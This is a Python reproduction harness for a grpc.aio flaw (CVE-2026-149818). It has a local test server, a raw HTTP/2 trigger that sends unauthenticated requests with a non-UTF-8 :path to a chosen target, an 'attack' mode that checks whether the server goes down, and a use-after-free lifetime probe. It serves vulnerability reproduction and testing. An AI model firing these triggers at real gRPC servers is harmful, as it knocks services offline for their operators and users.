#!/usr/bin/env python3
"""vulnz-8370 harness: grpc.aio non-UTF-8 request path (CVE-2026-149818).

Modes
  serve  --port N       grpc.aio server with one registered method and one
                        generic handler (the shape grpcio-tools >= 1.64 emits)
  raw    --target H:P   unauthenticated raw HTTP/2 request whose :path is not
                        valid UTF-8 (no gRPC client, no credentials)
  health --target H:P   registered + generic RPC health probes
  attack --target H:P   library-level trigger (raw bytes in the call's method)
                        plus pre/post health probes
  uaf                   in-process RPCState lifetime probe (root cause)

Exit codes
  0  healthy / state kept alive
  3  server stopped serving (denial of service)
  4  RPCState released while Core still holds pointers into it (UAF window)

Only the Python standard library and grpcio are used; no protobuf codegen.
"""
import argparse
import asyncio
import gc
import json
import signal
import socket
import struct
import sys
import time

import grpc
from grpc._cython import cygrpc

SERVICE = "test.EchoService"
METHOD = "/test.EchoService/Echo"
# :path bytes that are not valid UTF-8; a client can put any bytes on the wire
BAD_METHOD = b"/test.EchoService/Echo\xff\xfe"
PAYLOAD = b"vulnz-8370"

FRAME_TYPES = {0: "DATA", 1: "HEADERS", 2: "PRIORITY", 3: "RST_STREAM",
               4: "SETTINGS", 5: "PUSH_PROMISE", 6: "PING", 7: "GOAWAY",
               8: "WINDOW_UPDATE", 9: "CONTINUATION"}
PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"


# --------------------------------------------------------------------------
# server
# --------------------------------------------------------------------------
def echo(req, ctx):
    return req


def _handler():
    return grpc.unary_unary_rpc_method_handler(
        echo,
        request_deserializer=lambda b: b,
        response_serializer=lambda b: b,
    )


def build_server():
    server = grpc.aio.server()
    # What grpcio-tools >= 1.64 and grpcio-health-checking generate.
    server.add_registered_method_handlers(SERVICE, {"Echo": _handler()})
    server.add_generic_rpc_handlers(
        (grpc.method_handlers_generic_handler(SERVICE, {"Echo": _handler()}),)
    )
    return server


async def do_serve(port):
    server = build_server()
    bound = server.add_insecure_port("127.0.0.1:%d" % port)
    await server.start()
    print(json.dumps({"event": "listening", "port": bound}), flush=True)
    stop = asyncio.Event()
    loop = asyncio.get_running_loop()
    for sig in (signal.SIGTERM, signal.SIGINT):
        loop.add_signal_handler(sig, stop.set)
    await stop.wait()
    await server.stop(0)


# --------------------------------------------------------------------------
# raw HTTP/2 trigger
# --------------------------------------------------------------------------
def _hpack_literal_indexed_name(index, value):
    """Literal Header Field without Indexing, name from the static table."""
    assert 1 <= index <= 61 and len(value) < 127
    out = bytearray()
    if index < 15:
        out.append(0x00 | index)          # 4-bit prefix, no continuation
    else:
        out.append(0x0F)                  # 4-bit prefix, index continues
        rest = index - 15
        while rest >= 128:
            out.append(0x80 | (rest & 0x7F))
            rest >>= 7
        out.append(rest)
    out.append(len(value))                # 7-bit prefix, no Huffman
    out += value
    return bytes(out)


def _hpack_literal_new_name(name, value):
    assert len(name) < 127 and len(value) < 127
    return bytes([0x00, len(name)]) + name + bytes([len(value)]) + value


def _frame(ftype, flags, stream_id, payload=b""):
    return (struct.pack(">I", len(payload))[1:] + bytes([ftype, flags])
            + struct.pack(">I", stream_id) + payload)


def malformed_headers_frame(authority, stream_id=1):
    block = b"".join([
        b"\x83",                                              # :method POST
        b"\x86",                                              # :scheme http
        _hpack_literal_indexed_name(1, authority.encode()),   # :authority
        _hpack_literal_indexed_name(4, BAD_METHOD),           # :path raw bytes
        _hpack_literal_new_name(b"te", b"trailers"),
        _hpack_literal_indexed_name(31, b"application/grpc"),  # content-type
    ])
    return _frame(1, 0x04, stream_id, block)  # END_HEADERS


def _empty_request_frame(stream_id=1):
    """Zero-length gRPC message with END_STREAM: a complete request."""
    return _frame(0, 0x01, stream_id, b"\x00\x00\x00\x00\x00")


def _header_field(payload, name):
    """Find one HPACK literal field (no Huffman) in a decoded header block."""
    idx = payload.find(name)
    if idx <= 0:
        return None
    length = payload[idx + len(name)]
    value = payload[idx + len(name) + 1:idx + len(name) + 1 + length]
    return value.decode("ascii", "replace")


def _read_frames(sock, deadline):
    frames = []
    buf = b""
    while time.monotonic() < deadline:
        sock.settimeout(max(0.05, deadline - time.monotonic()))
        try:
            chunk = sock.recv(65535)
        except (socket.timeout, TimeoutError):
            break
        except OSError:
            break
        if not chunk:
            break
        buf += chunk
        while len(buf) >= 9:
            length = int.from_bytes(buf[0:3], "big")
            if len(buf) < 9 + length:
                break
            ftype, flags = buf[3], buf[4]
            sid = int.from_bytes(buf[5:9], "big") & 0x7FFFFFFF
            payload = buf[9:9 + length]
            buf = buf[9 + length:]
            rec = {
                "type": FRAME_TYPES.get(ftype, "UNKNOWN(%d)" % ftype),
                "flags": flags,
                "stream_id": sid,
                "len": length,
            }
            if rec["type"] in ("HEADERS", "DATA"):
                rec["payload_hex"] = payload.hex()
                if rec["type"] == "HEADERS":
                    rec["http_status"] = _header_field(payload, b":status")
                    rec["grpc_status"] = _header_field(payload, b"grpc-status")
                    rec["grpc_message"] = _header_field(payload, b"grpc-message")
            frames.append(rec)
            if len(frames) >= 16:
                return frames
    return frames


def do_raw(target, timeout):
    host, _, port = target.rpartition(":")
    result = {"target": target, "path_hex": BAD_METHOD.hex()}
    t0 = time.monotonic()
    try:
        sock = socket.create_connection((host, int(port)), timeout=timeout)
    except OSError as exc:
        result.update(connected=False,
                      error="%s: %s" % (type(exc).__name__, exc))
        return result
    try:
        sock.sendall(PREFACE + _frame(4, 0, 0)
                     + malformed_headers_frame(host)
                     + _empty_request_frame(1))
        frames = _read_frames(sock, t0 + timeout)
        result.update(connected=True, response_frames=frames,
                      response_frame_types=[f["type"] for f in frames],
                      elapsed_ms=int((time.monotonic() - t0) * 1000))
    except OSError as exc:
        result.update(connected=True,
                      error="%s: %s" % (type(exc).__name__, exc))
    finally:
        try:
            sock.close()
        except OSError:
            pass
    return result


# --------------------------------------------------------------------------
# library-level trigger + health probes
# --------------------------------------------------------------------------
def _call(channel, method, registered):
    return channel.unary_unary(
        method,
        request_serializer=lambda b: b,
        response_deserializer=lambda b: b,
        _registered_method=registered,
    )


async def _probe(target, registered, timeout=4.0):
    channel = grpc.aio.insecure_channel(target)
    rec = {"method": METHOD, "registered": registered}
    try:
        t0 = time.monotonic()
        resp = await _call(channel, METHOD, registered)(PAYLOAD, timeout=timeout)
        rec.update(ok=resp == PAYLOAD, status="OK",
                   elapsed_ms=int((time.monotonic() - t0) * 1000))
    except grpc.aio.AioRpcError as exc:
        rec.update(ok=False, status="RPC_ERROR", code=exc.code().name,
                   details=str(exc.details())[:200])
    except Exception as exc:  # noqa: BLE001 - socket/timeout failures
        rec.update(ok=False, status=type(exc).__name__, details=str(exc)[:200])
    finally:
        await channel.close()
    return rec


async def do_health(target, timeout=4.0):
    out = {"target": target}
    out["registered"] = await _probe(target, True, timeout)
    out["generic"] = await _probe(target, False, timeout)
    out["healthy"] = out["registered"]["ok"] or out["generic"]["ok"]
    return out


async def do_attack(target, timeout=4.0):
    out = {"target": target, "bad_method_hex": BAD_METHOD.hex()}
    out["pre_registered"] = await _probe(target, True, timeout)
    out["pre_generic"] = await _probe(target, False, timeout)

    # Library-level trigger: assign raw bytes as the call's method name, so the
    # HTTP/2 :path header carries bytes that are not valid UTF-8.
    channel = grpc.aio.insecure_channel(target)
    try:
        call = channel.unary_unary(METHOD, request_serializer=lambda b: b,
                                   response_deserializer=lambda b: b)
        call._method = BAD_METHOD
        try:
            await call(PAYLOAD, timeout=timeout)
            out["malformed"] = {"ok": True, "status": "OK"}
        except grpc.aio.AioRpcError as exc:
            out["malformed"] = {"ok": False, "status": "RPC_ERROR",
                                "code": exc.code().name,
                                "details": str(exc.details())[:200]}
        except Exception as exc:  # noqa: BLE001
            out["malformed"] = {"ok": False, "status": type(exc).__name__,
                                "details": str(exc)[:200]}
    finally:
        await channel.close()

    await asyncio.sleep(0.5)
    out["post_registered"] = await _probe(target, True, timeout)
    out["post_generic"] = await _probe(target, False, timeout)
    healthy = out["post_registered"]["ok"] or out["post_generic"]["ok"]
    out["server_healthy_after"] = healthy
    out["verdict"] = "healthy" if healthy else "denial_of_service"
    return out


# --------------------------------------------------------------------------
# RPCState lifetime probe
# --------------------------------------------------------------------------
def _rpc_state_count():
    gc.collect()
    return sum(1 for obj in gc.get_objects() if type(obj) is cygrpc.RPCState)


async def _wait_for(cond, timeout):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if cond():
            return True
        await asyncio.sleep(0.02)
    return cond()


async def do_uaf():
    out = {"probe": "rpc_state_lifetime"}
    server = build_server()
    server.add_insecure_port("127.0.0.1:0")
    await server.start()

    # The accept loop parks one request-call per registered method plus one
    # generic request-call.
    await _wait_for(lambda: _rpc_state_count() >= 2, 5.0)
    out["baseline"] = _rpc_state_count()

    task = asyncio.create_task(server._server._request_call())
    await _wait_for(lambda: _rpc_state_count() > out["baseline"], 5.0)
    out["parked"] = _rpc_state_count()

    task.cancel()
    try:
        await task
    except asyncio.CancelledError:
        pass
    # The cancelled coroutine drops its RPCState; Core still holds pointers
    # into rpc_state.call / details / request_metadata.
    await _wait_for(lambda: _rpc_state_count() < out["parked"], 1.0)
    out["after_cancel"] = _rpc_state_count()

    await server.stop(None)
    await _wait_for(lambda: _rpc_state_count() == 0, 5.0)
    out["after_stop"] = _rpc_state_count()

    out["state_released_while_core_armed"] = out["after_cancel"] < out["parked"]
    out["verdict"] = ("use_after_free_window"
                      if out["state_released_while_core_armed"]
                      else "state_kept_alive")
    return out


def main():
    p = argparse.ArgumentParser()
    p.add_argument("mode", choices=["serve", "raw", "health", "attack", "uaf"])
    p.add_argument("--port", type=int, default=50051)
    p.add_argument("--target", default="127.0.0.1:50051")
    p.add_argument("--timeout", type=float, default=4.0)
    p.add_argument("--out")
    args = p.parse_args()

    if args.mode == "serve":
        asyncio.run(do_serve(args.port))
        return 0

    if args.mode == "raw":
        res = do_raw(args.target, args.timeout)
        code = 0  # an unreachable server is a result, not a probe error
    elif args.mode == "health":
        res = asyncio.run(do_health(args.target, args.timeout))
        code = 0 if res["healthy"] else 3
    elif args.mode == "attack":
        res = asyncio.run(do_attack(args.target, args.timeout))
        code = 0 if res["server_healthy_after"] else 3
    else:
        res = asyncio.run(do_uaf())
        code = 4 if res["state_released_while_core_armed"] else 0

    res["grpcio_version"] = grpc.__version__
    text = json.dumps(res, indent=1, sort_keys=True)
    if args.out:
        with open(args.out, "w") as fh:
            fh.write(text + "\n")
    print(text)
    return code


if __name__ == "__main__":
    sys.exit(main())
